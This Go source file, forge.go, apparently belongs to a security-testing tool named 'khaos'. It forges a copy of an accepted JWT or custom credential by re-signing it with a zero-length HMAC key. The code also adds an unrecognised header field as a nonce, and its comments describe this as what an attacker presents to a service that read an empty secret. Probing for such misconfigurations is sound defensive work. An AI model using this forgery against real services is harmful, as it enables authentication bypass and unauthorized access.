// ©AngelaMos | 2026
// forge.go

package secretfile

import (
	"crypto/hmac"
	"crypto/sha256"
	"crypto/sha512"
	"encoding/base64"
	"encoding/json"
	"hash"
	"strings"
)

const (
	headerAlgorithm = "alg"

	// RFC 7515 section 4 has a verifier ignore a header it does not know.
	headerNonce = "khaos"
)

var jwtDigests = map[string]func() hash.Hash{
	"HS256": sha256.New,
	"HS384": sha512.New384,
	"HS512": sha512.New,
}

// Forge copies a credential the target accepts and signs the copy with a
// ZERO-LENGTH key, which is what an attacker presents to a service that may have
// read an empty secret. It reports false for a format khaos cannot sign.
//
// The nonce makes it a credential the target has not judged before. Without one
// a JWT keeps its own header, for a verifier that knows only that header.
func Forge(accepted, nonce string) (string, bool) {
	if strings.HasPrefix(accepted, Payload+separator) {
		return Token(nil, nonce), true
	}

	return forgeJWT(accepted, nonce)
}

func forgeJWT(accepted, nonce string) (string, bool) {
	segments := strings.Split(accepted, separator)
	if len(segments) != parts {
		return "", false
	}

	raw, err := base64.RawURLEncoding.DecodeString(segments[0])
	if err != nil {
		return "", false
	}

	var header map[string]any
	if err := json.Unmarshal(raw, &header); err != nil {
		return "", false
	}

	algorithm, _ := header[headerAlgorithm].(string)
	digest, known := jwtDigests[algorithm]
	if !known {
		return "", false
	}

	if nonce != "" {
		header[headerNonce] = nonce
		marked, err := json.Marshal(header)
		if err != nil {
			return "", false
		}
		segments[0] = base64.RawURLEncoding.EncodeToString(marked)
	}

	input := segments[0] + separator + segments[1]
	mac := hmac.New(digest, nil)
	mac.Write([]byte(input))

	return input + separator +
		base64.RawURLEncoding.EncodeToString(mac.Sum(nil)), true
}
